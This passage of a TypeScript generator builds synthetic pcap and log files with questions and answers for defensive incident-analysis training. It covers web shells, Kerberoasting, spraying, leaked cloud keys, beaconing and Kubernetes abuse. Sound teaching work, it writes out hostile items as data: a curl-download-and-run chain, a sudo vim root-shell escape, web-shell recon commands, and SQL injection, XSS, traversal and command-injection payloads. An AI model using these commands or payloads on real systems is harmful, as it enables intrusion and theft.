  save(`${P(lv, "ntpamp")}.pcap`, p.buf(), { level: lv[1], kind: "pcap", type: "ntpamp", title: "NTP amplification DDoS against the portal", goal: "Show that the flood is reflected traffic, not a direct attack.", packets: p.n,
    steps: ["Statistics → Conversations → IPv4: many sources, one destination.", "Filter ntp && ntp.priv.reqcode == 42 (MON_GETLIST_1) or simply udp.srcport == 123.", "Statistics → I/O Graph to see the burst."],
    qa: [["Which IP is the victim?", victim], ["How many reflectors send traffic?", String(refl)], ["How many response packets, and why are they large?", `${count} packets of 468 bytes of NTP mode-7 monlist data — small spoofed requests produce large replies (amplification).`], ["Can you block the attackers' real IPs from this capture?", "No — the sources are reflectors (open NTP servers); the attacker spoofed the victim's address. Mitigation is upstream filtering/scrubbing."]],
    detect: "Upstream DDoS scrubbing; rate-limit UDP 123 inbound to non-NTP servers; alert on inbound UDP floods from source port 123." });
}
function genWebshell(lv: Lv) {
  const r = rng(seedOf("webshell" + lv[0])), p = new Pcap(), atk = EXT(r), web = "10.10.5.81", shell = `/uploads/avatar_${int(r, 10, 99)}.php`; let t = T0;
  const cmds: [string, string][] = [["whoami", "corp\\iusr_web"], ["hostname", "WEB-02"], ["ipconfig /all", "IPv4 Address. . . : 10.10.5.81"], ["net user", "Administrator  Guest  iusr_web  svc_backup"], ["net group \"domain admins\" /domain", "Access is denied."], ["dir C:\\inetpub\\wwwroot\\config", "web.config  db.conf"], ["type C:\\inetpub\\wwwroot\\config\\db.conf", "server=10.10.6.15;db=shop;user=REDACTED_FOR_TRAINING"]];
  const n = Math.min(cmds.length, 3 + Math.floor(lv[2] / 2));
  t = benignWeb(p, r, t, 4 * lv[2], WS(r, 8));
  t = p.session(t + 2, atk, web, 44000, 80, [[`POST /upload.php HTTP/1.1\r\nHost: shop.corp.example\r\nContent-Type: multipart/form-data; boundary=x\r\n\r\n--x\r\nContent-Disposition: form-data; name="avatar"; filename="${shell.split("/").pop()}"\r\nContent-Type: image/png\r\n\r\n[training placeholder — not a real web shell]\r\n--x--\r\n`, "HTTP/1.1 200 OK\r\nContent-Length: 18\r\n\r\nUpload successful."]]);
  for (let i = 0; i < n; i++) { const [c, o] = cmds[i]; const body = `c=${encodeURIComponent(c)}`; t = p.session(t + 3 + r() * 6, atk, web, 44100 + i, 80, [[`POST ${shell} HTTP/1.1\r\nHost: shop.corp.example\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: ${body.length}\r\n\r\n${body}`, `HTTP/1.1 200 OK\r\nContent-Length: ${o.length}\r\n\r\n${o}`]]); }
  t = benignWeb(p, r, t, 2 * lv[2], WS(r, 5));
  save(`${P(lv, "webshell")}.pcap`, p.buf(), { level: lv[1], kind: "pcap", type: "webshell", title: "Web shell: upload, then commands over HTTP", goal: "Find how the shell got in and what the attacker ran.", packets: p.n,
    steps: ["Filter http.request.method == \"POST\".", "Look for a file upload, then repeated POSTs to that file under /uploads/.", "Follow HTTP Stream on each POST and read the c= parameter and the response."],
    qa: [["How was the shell planted?", `A POST to /upload.php with a .php file named as an avatar, saved as ${shell}`], ["Which IP controls it?", atk], ["How many commands were run, and what was the first?", `${n}; first: ${cmds[0][0]} (answer ${cmds[0][1]})`], ["What is the most serious thing the attacker learned?", n >= 7 ? "The database connection details in db.conf (server 10.10.6.15) — rotate those credentials." : n >= 4 ? "Local accounts and the network configuration — reconnaissance for the next step." : "The account the web server runs as and the host name."]],
    detect: "Block script execution in upload folders; alert on POSTs to newly created .php files; EDR alert on w3wp.exe/php spawning cmd.exe." });
}

/* ================================================================ logs */
const usersPool = ["m.saad", "h.lotfy", "a.helmy", "s.lotfy", "n.adel", "k.fouad", "d.kamal", "r.sobhy", "f.gamal", "l.hassan", "m.rashad", "j.fathy", "n.hamdy", "a.badr", "h.taha"];
function csv(rows: (string | number)[][]) { return rows.map(r => r.map(v => { const s = String(v); return /[",\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s; }).join(",")).join("\n") + "\n"; }
function genKerb(lv: Lv) {
  const r = rng(seedOf("kerb" + lv[0])); const rows: (string | number)[][] = [["TimeCreated", "EventID", "Computer", "TargetUserName", "ServiceName", "TicketEncryptionType", "IpAddress", "Status"]];
  const atkUser = "j.fathy", atkIp = "10.20.5.44"; const spns = ["svc_sql", "svc_backup", "svc_iis", "svc_report", "svc_sharepoint", "svc_scan", "svc_crm"].slice(0, 3 + Math.floor(lv[2] / 2)); let t = T0;
  for (let i = 0; i < 25 * lv[2]; i++) { t += r() * 60; rows.push([iso(t), 4769, "DC-01", pick(r, usersPool) + "@CORP.EXAMPLE", pick(r, ["krbtgt", "CIFS/FS-01", "HTTP/intranet", "LDAP/DC-01"]), "0x12", `10.20.${int(r, 3, 9)}.${int(r, 10, 240)}`, "0x0"]); }
  const tb = t; for (const s of spns) { t += lv[0] === "S" ? 40 + r() * 80 : 0.5; rows.push([iso(t), 4769, "DC-01", `${atkUser}@CORP.EXAMPLE`, s, "0x17", `::ffff:${atkIp}`, "0x0"]); }
  if (lv[2] >= 6) rows.push([iso(tb + 30), 4769, "DC-01", "svc_monitor@CORP.EXAMPLE", "svc_legacy", "0x17", "::ffff:10.10.4.20", "0x0"]);
  const head = rows.shift()!; rows.sort((a, b) => String(a[0]).localeCompare(String(b[0]))); rows.unshift(head);
  const text = csv(rows);
  save(`${P(lv, "log_kerb")}.csv`, text, { level: lv[1], kind: "log", type: "log_kerb", title: "Kerberoasting in domain controller logs", goal: "Find the account that requested RC4 service tickets for many service accounts.", lines: rows.length,
    steps: ["Filter TicketEncryptionType = 0x17 (RC4) — modern clients use 0x12 (AES).", "Group the RC4 rows by TargetUserName and count distinct ServiceName.", "Note the source IP and how close together the requests are."],
    qa: [["Which account requested the RC4 tickets, from which IP?", `${atkUser} from ${atkIp}`], ["How many service accounts were targeted?", `${spns.length}: ${spns.join(", ")}`], ["Why does encryption type 0x17 matter?", "RC4-HMAC tickets are fast to crack offline; requesting them for many SPNs is the Kerberoasting pattern (T1558.003)."], ...(lv[2] >= 6 ? [["Is svc_monitor's single RC4 request part of the attack?", "No — one request from a monitoring server for a legacy service is a known benign pattern; the attack is the burst from one user."] as [string, string]] : [])],
    detect: "Alert when one account requests RC4 service tickets for several SPNs in a short window; disable RC4; long passwords or gMSA for service accounts." });
}
function genSpray(lv: Lv) {
  const r = rng(seedOf("spray" + lv[0])); const rows: (string | number)[][] = [["TimeCreated", "EventID", "Computer", "TargetUserName", "IpAddress", "LogonType", "Status", "SubStatus"]];
  const ip = EXT(r); const targets = usersPool.slice(0, 6 + lv[2]); const hit = targets[int(r, 2, targets.length - 1)]; let t = T0;
  for (let i = 0; i < 20 * lv[2]; i++) { t += r() * 90; const u = pick(r, usersPool); rows.push([iso(t), 4624, "VPN-GW-01", u, `10.20.${int(r, 3, 9)}.${int(r, 10, 240)}`, 3, "0x0", "0x0"]); if (r() < 0.15) rows.push([iso(t - 5), 4625, "VPN-GW-01", u, `10.20.${int(r, 3, 9)}.${int(r, 10, 240)}`, 3, "0xc000006d", "0xc000006a"]); }
  let fails = 0; for (const u of targets) { t += lv[0] === "S" ? 120 + r() * 200 : 2 + r() * 3; if (u === hit) rows.push([iso(t), 4624, "VPN-GW-01", u, ip, 3, "0x0", "0x0"]); else { rows.push([iso(t), 4625, "VPN-GW-01", u, ip, 3, "0xc000006d", "0xc000006a"]); fails++; } }
  const head = rows.shift()!; rows.sort((a, b) => String(a[0]).localeCompare(String(b[0]))); rows.unshift(head);
  save(`${P(lv, "log_spray")}.csv`, csv(rows), { level: lv[1], kind: "log", type: "log_spray", title: "Password spraying against the VPN", goal: "Find one source trying one password across many accounts — and the account that worked.", lines: rows.length,
    steps: ["Filter EventID 4625 and group by IpAddress — count distinct TargetUserName.", "SubStatus 0xc000006a = wrong password for an existing account.", "Look for a 4624 success from the same IP."],
    qa: [["Which IP sprays, and how many accounts failed?", `${ip}; ${fails} accounts`], ["Which account was compromised?", `${hit} — a successful logon (4624) from ${ip} in the middle of the failures`], ["Why is this spraying and not brute force?", "Few attempts per account (one) across many accounts avoids lockout thresholds."], ["First action?", `Disable or reset ${hit}, revoke its sessions, block ${ip}, and check what ${hit} accessed after the logon.`]],
    detect: "Alert on one source failing for many distinct accounts in a window; MFA on VPN; smart lockout." });
}
function genAuditd(lv: Lv) {
  const r = rng(seedOf("auditd" + lv[0])); const L: string[] = []; let t = T0, id = 1000; const host = "srv-app-07";
  const ev = (exe: string, args: string[], uid: number, auid: number, tty = "pts0") => { t += r() * 30; id++; L.push(`type=SYSCALL msg=audit(${t.toFixed(3)}:${id}): arch=c000003e syscall=59 success=yes exit=0 ppid=${int(r, 900, 3000)} pid=${int(r, 3001, 9000)} auid=${auid} uid=${uid} gid=${uid} euid=${uid} tty=${tty} comm="${exe.split("/").pop()}" exe="${exe}" key="exec" hostname=${host}`); L.push(`type=EXECVE msg=audit(${t.toFixed(3)}:${id}): argc=${args.length} ${args.map((a, i) => `a${i}="${a}"`).join(" ")}`); };
  for (let i = 0; i < 10 * lv[2]; i++) { const [e, a] = pick(r, [["/usr/bin/ls", ["ls", "-la", "/var/log"]], ["/usr/bin/systemctl", ["systemctl", "status", "nginx"]], ["/usr/bin/grep", ["grep", "error", "/var/log/syslog"]], ["/usr/bin/df", ["df", "-h"]]] as [string, string[]][]); ev(e, a, 1001, 1001); }
  const url = "http://203.0.113.45/update.sh";
  ev("/usr/bin/curl", ["curl", "-s", "-o", "/tmp/.u.sh", url], 1002, 1002);
  ev("/usr/bin/chmod", ["chmod", "+x", "/tmp/.u.sh"], 1002, 1002);
  ev("/usr/bin/bash", ["bash", "/tmp/.u.sh"], 1002, 1002);
  ev("/usr/bin/sudo", ["sudo", "find", "/", "-perm", "-4000", "-type", "f"], 0, 1002);
  if (lv[2] >= 3) ev("/usr/bin/crontab", ["crontab", "-l"], 1002, 1002);
  if (lv[2] >= 6) { ev("/usr/bin/sudo", ["sudo", "/usr/bin/vim", "-c", ":!/bin/sh"], 0, 1002); ev("/bin/sh", ["sh"], 0, 1002); }
  for (let i = 0; i < 4 * lv[2]; i++) ev("/usr/bin/ls", ["ls", "/opt/app"], 1001, 1001);
  save(`${P(lv, "log_auditd")}.log`, L.join("\n") + "\n", { level: lv[1], kind: "log", type: "log_auditd", title: "Linux auditd: download, execute, escalate", goal: "Rebuild what the deploy account did, step by step.", lines: L.length,
    steps: ["grep 'type=EXECVE' FILE to see command lines; pair each with the SYSCALL line by the audit id.", "Filter auid=1002 (the login user, kept even after sudo).", "Look for downloads to /tmp, chmod +x, execution, then sudo."],
    qa: [["Which user (auid) runs the suspicious chain on which host?", `auid 1002 on ${host}`], ["What was downloaded, and where was it saved?", `${url} saved as /tmp/.u.sh (hidden file in /tmp)`], ["What does the sudo find command look for?", "SUID binaries (-perm -4000) — candidates for privilege escalation."], ["Did the user get a root shell?", lv[2] >= 6 ? "Yes — sudo vim -c ':!/bin/sh' spawns sh as uid 0 (a GTFOBins escape through an allowed sudo command)." : "Not in this log — only discovery (sudo find) ran as root."]],
    detect: "auditd rules on execve from /tmp, curl|wget writing to /tmp, and sudo to editors/pagers; restrict sudoers to exact commands." });
}
function genSignin(lv: Lv) {
  const r = rng(seedOf("signin" + lv[0])); const rows: any[] = []; let t = T0; const victim = "r.sobhy@corp.example";
  const locs = [["Cairo", "EG", "41.33.10.20"], ["Alexandria", "EG", "41.33.80.11"]];
  for (let i = 0; i < 20 * lv[2]; i++) { t += r() * 300; const [c, cc, ip] = pick(r, locs); rows.push({ createdDateTime: iso(t), userPrincipalName: pick(r, usersPool.filter(u => u !== "r.sobhy")) + "@corp.example", appDisplayName: pick(r, ["Office 365 Exchange Online", "Microsoft Teams", "SharePoint Online"]), ipAddress: ip, location: { city: c, countryOrRegion: cc }, status: { errorCode: 0 }, mfaDetail: { authMethod: "Mobile app notification" }, clientAppUsed: "Browser" }); }
  const t1 = t + 60; rows.push({ createdDateTime: iso(t1), userPrincipalName: victim, appDisplayName: "Office 365 Exchange Online", ipAddress: "41.33.10.20", location: { city: "Cairo", countryOrRegion: "EG" }, status: { errorCode: 0 }, mfaDetail: { authMethod: "Mobile app notification" }, clientAppUsed: "Browser" });
  const gap = lv[0] === "S" ? 47 : 12; const far = { city: "Amsterdam", countryOrRegion: "NL" };
  if (lv[2] >= 6) for (let i = 0; i < 3; i++) rows.push({ createdDateTime: iso(t1 + gap * 60 - 120 + i * 20), userPrincipalName: victim, appDisplayName: "Office 365 Exchange Online", ipAddress: "198.51.100.77", location: far, status: { errorCode: 500121, failureReason: "Authentication failed during strong authentication request" }, mfaDetail: { authMethod: "Mobile app notification" }, clientAppUsed: "Browser" });
  rows.push({ createdDateTime: iso(t1 + gap * 60), userPrincipalName: victim, appDisplayName: "Office 365 Exchange Online", ipAddress: "198.51.100.77", location: far, status: { errorCode: 0 }, mfaDetail: { authMethod: "Mobile app notification" }, clientAppUsed: lv[0] === "S" ? "Exchange ActiveSync" : "Browser" });
  rows.sort((a, b) => a.createdDateTime.localeCompare(b.createdDateTime));
  save(`${P(lv, "log_signin")}.jsonl`, rows.map(x => JSON.stringify(x)).join("\n") + "\n", { level: lv[1], kind: "log", type: "log_signin", title: "Cloud sign-ins: impossible travel", goal: "Find the account used from two places too far apart for the time between them.", lines: rows.length,
    steps: ["jq -c 'select(.status.errorCode==0) | [.createdDateTime,.userPrincipalName,.location.city,.ipAddress]' FILE", "Group by user and compare consecutive cities and times.", "Check MFA failures (errorCode 500121) just before a success."],
    qa: [["Which account shows impossible travel?", victim], ["Which two locations and how many minutes apart?", `Cairo (41.33.10.20) then Amsterdam (198.51.100.77), ${gap} minutes apart`], ...(lv[2] >= 6 ? [["What happened just before the foreign success?", "Three failed strong-authentication attempts — MFA push fatigue: the user finally approved a prompt they did not start."] as [string, string]] : []), ["Which app was accessed from abroad?", lv[0] === "S" ? "Exchange Online through Exchange ActiveSync — a legacy protocol often used to sync a stolen mailbox." : "Exchange Online (mail)"]],
    detect: "Impossible-travel and new-country risk detections; number matching for MFA; block legacy authentication." });
}
function genCloudTrail(lv: Lv) {
  const r = rng(seedOf("cloudtrail" + lv[0])); const rows: any[] = []; let t = T0; const key = "AKIAEXAMPLETRAIN0007", atk = EXT(r), bucket = "ds-customer-exports";
  const ev = (name: string, src: string, ip: string, user: string, k: string, extra: any = {}) => { t += r() * 40; rows.push({ eventTime: iso(t), eventSource: src, eventName: name, awsRegion: "eu-central-1", sourceIPAddress: ip, userAgent: ip === atk ? "aws-cli/2.13.0 Python/3.11 Linux" : "aws-sdk-java/2.20", userIdentity: { type: "IAMUser", userName: user, accessKeyId: k }, ...extra }); };
  for (let i = 0; i < 15 * lv[2]; i++) ev(pick(r, ["PutObject", "GetObject", "DescribeInstances"]), pick(r, ["s3.amazonaws.com", "ec2.amazonaws.com"]), "10.40.7.20", "svc-reporting", key, { requestParameters: { bucketName: "ds-reports" } });
  ev("GetCallerIdentity", "sts.amazonaws.com", atk, "svc-reporting", key); ev("ListBuckets", "s3.amazonaws.com", atk, "svc-reporting", key);
  const objs = 5 + lv[2] * 4; for (let i = 0; i < objs; i++) ev("GetObject", "s3.amazonaws.com", atk, "svc-reporting", key, { requestParameters: { bucketName: bucket, key: `exports/2027-04/customers_${i}.csv` } });
  if (lv[2] >= 3) { ev("CreateUser", "iam.amazonaws.com", atk, "svc-reporting", key, { requestParameters: { userName: "backup-sync" } }); ev("CreateAccessKey", "iam.amazonaws.com", atk, "svc-reporting", key, { requestParameters: { userName: "backup-sync" } }); }
  if (lv[2] >= 6) ev("StopLogging", "cloudtrail.amazonaws.com", atk, "svc-reporting", key, { requestParameters: { name: "org-trail" }, errorCode: "AccessDenied" });
  save(`${P(lv, "log_cloudtrail")}.jsonl`, rows.map(x => JSON.stringify(x)).join("\n") + "\n", { level: lv[1], kind: "log", type: "log_cloudtrail", title: "Cloud audit log: a leaked access key", goal: "Show the key is used from a new place and what the attacker did with it.", lines: rows.length,
    steps: ["jq -r '[.eventTime,.sourceIPAddress,.userAgent,.eventName] | @tsv' FILE", "Group by sourceIPAddress for the same accessKeyId.", "List the IAM and CloudTrail events from the new IP (persistence and defence evasion)."],
    qa: [["Which access key is abused, and from which IP?", `${key} (svc-reporting) from ${atk} — normally used only from 10.40.7.20 by an SDK`], ["What was taken?", `${objs} objects from s3://${bucket}/exports/2027-04/ (customer CSVs)`], ["What is the first response step?", "Deactivate the key, then review every action it made from the new IP and start the data-breach assessment for the customer exports."], ...(lv[2] >= 3 ? [["How did the attacker try to keep access?", "CreateUser backup-sync + CreateAccessKey for it — a second identity that survives rotating the leaked key."] as [string, string]] : []), ...(lv[2] >= 6 ? [["Did they try to hide?", "Yes — StopLogging on org-trail, denied (AccessDenied)."] as [string, string]] : [])],
    detect: "Alert on an access key used from a new IP/user agent, IAM CreateUser/CreateAccessKey by service users, and any StopLogging; rotate keys, use roles instead of long-lived keys." });
}
function genProxy(lv: Lv) {
  const r = rng(seedOf("proxy" + lv[0])); const L: string[] = []; let t = T0; const host = `10.20.7.${int(r, 20, 99)}`, ua = "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)", dl = "http://files-cdn-update.example/setup_patch.exe", c2 = "198.51.100.140";
  const line = (src: string, m: string, url: string, st: number, bytes: number, cat: string, act: string, agent: string) => { t += r() * 20; L.push(`${iso(t)} ${src} ${m} ${url} ${st} ${bytes} "${cat}" ${act} "${agent}"`); };
  for (let i = 0; i < 25 * lv[2]; i++) line(`10.20.${int(r, 3, 9)}.${int(r, 10, 240)}`, "GET", pick(r, ["https://intranet.corp.example/", "https://news.example/today", "https://cdn.example/lib.js", "https://login.cloud.example/"]), 200, int(r, 800, 90000), pick(r, ["Business", "News", "Technology"]), "allowed", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)");
  line(host, "GET", dl, 200, 482304, "Uncategorized", "allowed", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)");
  const beacons = 6 + lv[2] * 2; for (let i = 0; i < beacons; i++) { t += lv[0] === "S" ? 280 + r() * 40 : 55 + r() * 10; L.push(`${iso(t)} ${host} POST http://${c2}/api/v2/poll 200 ${int(r, 180, 260)} "Uncategorized" allowed "${ua}"`); }
  L.sort();
  save(`${P(lv, "log_proxy")}.log`, L.join("\n") + "\n", { level: lv[1], kind: "log", type: "log_proxy", title: "Proxy log: download, then beaconing", goal: "Find the risky download and the regular check-ins that follow.", lines: L.length,
    steps: ["grep Uncategorized FILE", "awk '{print $2, $4}' FILE | sort | uniq -c | sort -rn | head  (source + URL counts)", "Compare the User-Agent of the beacons with normal browser traffic."],
    qa: [["Which host downloaded what?", `${host} downloaded ${dl} (472 KB executable from an uncategorized domain)`], ["Where does it beacon, and how often?", `POST http://${c2}/api/v2/poll — ${beacons} times, ${lv[0] === "S" ? "about every 5 minutes with jitter" : "about every minute"}`], ["What gives the beacon away?", `Its User-Agent "${ua}" (IE6 on Windows XP) does not match the company's Windows 10 browsers, and it talks to a bare IP.`]],
    detect: "Block executables from uncategorized sites; alert on rare user agents and periodic POSTs to bare IPs." });
}
function genWaf(lv: Lv) {
  const r = rng(seedOf("waf" + lv[0])); const L: string[] = []; let t = T0; const atk = EXT(r);
  const rules: [string, string, string][] = [["942100", "SQL Injection Attack Detected via libinjection", "/search?q=1' OR 1=1--"], ["941100", "XSS Attack Detected via libinjection", "/comment?text=<script>alert(1)</script>"], ["930120", "OS File Access Attempt", "/download?file=../../etc/passwd"], ["932160", "Remote Command Execution: Unix Shell Code Found", "/ping?host=127.0.0.1;cat%20/etc/passwd"]];
  for (let i = 0; i < 20 * lv[2]; i++) { t += r() * 30; L.push(`${iso(t)} client=10.20.${int(r, 3, 9)}.${int(r, 10, 240)} host=portal.corp.example method=GET uri=${pick(r, ["/", "/login", "/orders", "/api/orders/1042"])} status=200 action=pass rule=- msg="-"`); }
  const n = 6 + lv[2] * 2; let blocked = 0; const used = new Set<string>();
  for (let i = 0; i < n; i++) { const [id, msg, uri] = rules[i % rules.length]; used.add(id); t += 2 + r() * 4; L.push(`${iso(t)} client=${atk} host=portal.corp.example method=GET uri=${uri} status=403 action=block rule=${id} msg="${msg}"`); blocked++; }
  const bypass = "/download?file=..%252f..%252fconfig%252fapp.yml";
  t += 5; L.push(`${iso(t)} client=${atk} host=portal.corp.example method=GET uri=${bypass} status=200 action=pass rule=- msg="-" bytes=2210`);
  L.sort();
  save(`${P(lv, "log_waf")}.log`, L.join("\n") + "\n", { level: lv[1], kind: "log", type: "log_waf", title: "WAF log: blocked attacks and one that got through", goal: "Summarise the attack and find the request the WAF let pass.", lines: L.length,
    steps: ["grep action=block FILE | awk '{print $2}' | sort | uniq -c", "grep -o 'rule=[0-9]*' FILE | sort | uniq -c", "grep 'client=ATTACKER' FILE | grep action=pass  — what did the attacker get through?"],
    qa: [["Which IP attacks, and how many requests were blocked?", `${atk}; ${blocked}`], ["Which rule IDs fired?", [...used].sort().join(", ")], ["Which request passed, and why is it dangerous?", `${bypass} — double URL encoding (%252f = '/') evaded the path-traversal rule and returned 2,210 bytes of a config file.`]],
    detect: "Decode URLs fully before matching (paranoia level / normalisation); alert on any 200 from a client that was blocked many times." });
}
function genK8s(lv: Lv) {
  const r = rng(seedOf("k8s" + lv[0])); const rows: any[] = []; let t = T0; const user = "dev-ci@corp.example", ns = "payments";
  const ev = (verb: string, res: string, name: string, u: string, extra: any = {}, sub?: string) => { t += r() * 25; rows.push({ kind: "Event", apiVersion: "audit.k8s.io/v1", stage: "ResponseComplete", requestReceivedTimestamp: iso(t), verb, user: { username: u }, sourceIPs: [u === user ? "10.40.9.31" : "10.40.2.10"], objectRef: { resource: res, namespace: ns, name, ...(sub ? { subresource: sub } : {}) }, responseStatus: { code: 200 }, ...extra }); };
  for (let i = 0; i < 12 * lv[2]; i++) ev(pick(r, ["get", "list", "watch"]), pick(r, ["pods", "deployments", "configmaps"]), "", pick(r, ["system:serviceaccount:monitoring:prometheus", "argocd@corp.example"]));
  ev("create", "pods", "api-7d9f-x2", user, {}, "exec");
  ev("list", "secrets", "", user); ev("get", "secrets", "payments-db-credentials", user);
  if (lv[2] >= 3) ev("create", "pods", "debug-tools", user, { requestObject: { spec: { hostPID: true, containers: [{ name: "x", image: "registry.example/busybox:1.36", securityContext: { privileged: true } }] } } });
  if (lv[2] >= 6) ev("create", "clusterrolebindings", "ci-admin", user, { requestObject: { roleRef: { name: "cluster-admin" }, subjects: [{ kind: "User", name: user }] } });
  rows.sort((a, b) => a.requestReceivedTimestamp.localeCompare(b.requestReceivedTimestamp));
  save(`${P(lv, "log_k8s")}.jsonl`, rows.map(x => JSON.stringify(x)).join("\n") + "\n", { level: lv[1], kind: "log", type: "log_k8s", title: "Kubernetes audit: from exec to cluster admin", goal: "Trace a CI identity doing things CI never does.", lines: rows.length,
    steps: ["jq -c 'select(.user.username|test(\"dev-ci\")) | [.requestReceivedTimestamp,.verb,.objectRef.resource,.objectRef.subresource,.objectRef.name]' FILE", "Look for pods/exec, secrets reads, privileged pods and RBAC changes.", "Compare with the normal readers (Prometheus, Argo CD)."],
    qa: [["Which identity misbehaves, in which namespace?", `${user} in ${ns}`], ["Which secret was read?", "payments-db-credentials"], ["How did it get a shell?", "pods/exec into api-7d9f-x2"], ...(lv[2] >= 3 ? [["What is dangerous about debug-tools?", "privileged: true with hostPID — a container that can escape to the node."] as [string, string]] : []), ...(lv[2] >= 6 ? [["How did it make the access permanent?", "ClusterRoleBinding ci-admin giving itself cluster-admin."] as [string, string]] : [])],
    detect: "Alert on pods/exec, secrets get/list by CI identities, privileged pods (admission policy: deny) and new cluster-admin bindings." });
}
function genVpn(lv: Lv) {
  const r = rng(seedOf("vpn" + lv[0])); const L: string[] = []; let t = T0; const victim = "l.hassan";
  for (let i = 0; i < 15 * lv[2]; i++) { t += r() * 400; const u = pick(r, usersPool.filter(x => x !== victim)); L.push(`${iso(t)} vpn-gw-01 session-start user=${u} src=41.33.${int(r, 10, 90)}.${int(r, 2, 250)} country=EG assigned=10.99.0.${int(r, 2, 250)} client=SecureConnect/5.1`); }
  const s1 = t + 30, s2 = s1 + 1800; L.push(`${iso(s1)} vpn-gw-01 session-start user=${victim} src=41.33.22.14 country=EG assigned=10.99.0.41 client=SecureConnect/5.1`);
  L.push(`${iso(s2)} vpn-gw-01 session-start user=${victim} src=203.0.113.66 country=${lv[0] === "S" ? "EG" : "RO"} assigned=10.99.0.42 client=${lv[0] === "S" ? "openconnect/9.12" : "SecureConnect/5.1"}`);
  L.push(`${iso(s2 + 900)} vpn-gw-01 session-end user=${victim} assigned=10.99.0.42 bytes_in=${18 * 1048576} bytes_out=${612 * 1048576}`);
  L.push(`${iso(s2 + 2400)} vpn-gw-01 session-end user=${victim} assigned=10.99.0.41 bytes_in=${40 * 1048576} bytes_out=${3 * 1048576}`);
  L.sort();
  save(`${P(lv, "log_vpn")}.log`, L.join("\n") + "\n", { level: lv[1], kind: "log", type: "log_vpn", title: "VPN: one account, two sessions at once", goal: "Find the overlapping sessions and judge which one is the intruder.", lines: L.length,
    steps: ["grep session- FILE | grep user=NAME  for each user with more than one start.", "Pair session-start and session-end by assigned IP.", "Compare source IP, country, client and bytes."],
    qa: [["Which account has overlapping sessions?", victim], ["Which session is suspicious?", lv[0] === "S" ? "203.0.113.66 (10.99.0.42) — same country, so geo rules miss it, but it uses a different VPN client (openconnect) and overlaps the user's normal session." : "203.0.113.66 from Romania (10.99.0.42), started while the Cairo session was still active."], ["What does the byte count suggest?", "612 MB uploaded (bytes_out) in 15 minutes — possible data theft."]],
    detect: "Alert on concurrent sessions for one user, new client software, and large uploads over VPN; require device certificates." });
}
function genDb(lv: Lv) {
  const r = rng(seedOf("db" + lv[0])); const L: string[] = []; let t = T0; const acct = "app_reporting";
  for (let i = 0; i < 20 * lv[2]; i++) { t += r() * 200; L.push(`${iso(t)} db=shop host=10.10.6.15 user=app_web client=10.10.5.80 action=SELECT object=orders rows=${int(r, 1, 30)} duration_ms=${int(r, 2, 40)}`); }
  const night = Date.parse("2027-04-15T01:12:00Z") / 1000; const rows = 48210 + lv[2] * 1000;
  L.push(`${new Date(night * 1000).toISOString().replace(".000", "")} db=shop host=10.10.6.15 user=${acct} client=10.20.7.88 action=SELECT object=customers rows=${rows} duration_ms=9120`);
  L.push(`${new Date((night + 40) * 1000).toISOString().replace(".000", "")} db=shop host=10.10.6.15 user=${acct} client=10.20.7.88 action=SELECT object=payment_cards_masked rows=${Math.round(rows / 3)} duration_ms=4100`);
  if (lv[2] >= 3) L.push(`${new Date((night + 95) * 1000).toISOString().replace(".000", "")} db=shop host=10.10.6.15 user=${acct} client=10.20.7.88 action=BACKUP object=shop target=\\\\10.20.7.88\\share\\shop.bak rows=- duration_ms=61000`);
  for (let i = 0; i < 6 * lv[2]; i++) { L.push(`${new Date((Date.parse("2027-04-15T06:00:00Z") / 1000 + i * 600) * 1000).toISOString().replace(".000", "")} db=shop host=10.10.6.15 user=${acct} client=10.10.5.90 action=SELECT object=orders_daily rows=${int(r, 100, 400)} duration_ms=${int(r, 20, 90)}`); }
  L.sort();
  save(`${P(lv, "log_db")}.log`, L.join("\n") + "\n", { level: lv[1], kind: "log", type: "log_db", title: "Database audit: a reporting account at 1 a.m.", goal: "Find the bulk read that does not match the account's normal job.", lines: L.length,
    steps: ["awk '{print $4, $5, $7}' FILE | sort | uniq -c  (user, client, object)", "Sort by rows= to find the largest reads.", "Compare the client IP and time with the account's normal reporting job."],
    qa: [["Which account, from which client?", `${acct} from 10.20.7.88 (a workstation) — its normal client is the report server 10.10.5.90`], ["What was read, and how many rows?", `customers (${rows} rows) and payment_cards_masked (${Math.round(rows / 3)} rows) at 01:12 UTC`], ...(lv[2] >= 3 ? [["What else happened?", "A full database BACKUP written to a share on the same workstation (\\\\10.20.7.88\\share\\shop.bak)."] as [string, string]] : []), ["Is personal data involved?", "Yes — customer records: start the breach-notification assessment with the DPO."]],
    detect: "Baseline per account (client, hours, tables, row counts); alert on bulk reads from new clients and BACKUP to non-standard targets." });
}

export function generate() {
  fs.mkdirSync(OUT, { recursive: true }); entries.length = 0;
  for (const lv of LEVELS) { ipId = 1; genRdp(lv); genSqli(lv); genLlmnr(lv); genSni(lv); genModbus(lv); genSmtp(lv); genStratum(lv); genDhcp(lv); genNtp(lv); genWebshell(lv); genKerb(lv); genSpray(lv); genAuditd(lv); genSignin(lv); genCloudTrail(lv); genProxy(lv); genWaf(lv); genK8s(lv); genVpn(lv); genDb(lv); }
  fs.writeFileSync(path.join(OUT, "more_manifest.js"), `/* Training files batch 2 (generated by scripts/training/generate.ts — do not edit) */\nwindow.LABS_MANIFEST = (window.LABS_MANIFEST || []).concat(${JSON.stringify(entries)});\n`);
  return entries;
}
if (process.argv[1] && path.resolve(process.argv[1]) === fileURLToPath(import.meta.url)) { const e = generate(); console.log(`training files: ${e.length} written (${e.filter(x => x.kind === "pcap").length} pcap, ${e.filter(x => x.kind === "log").length} logs)`); }
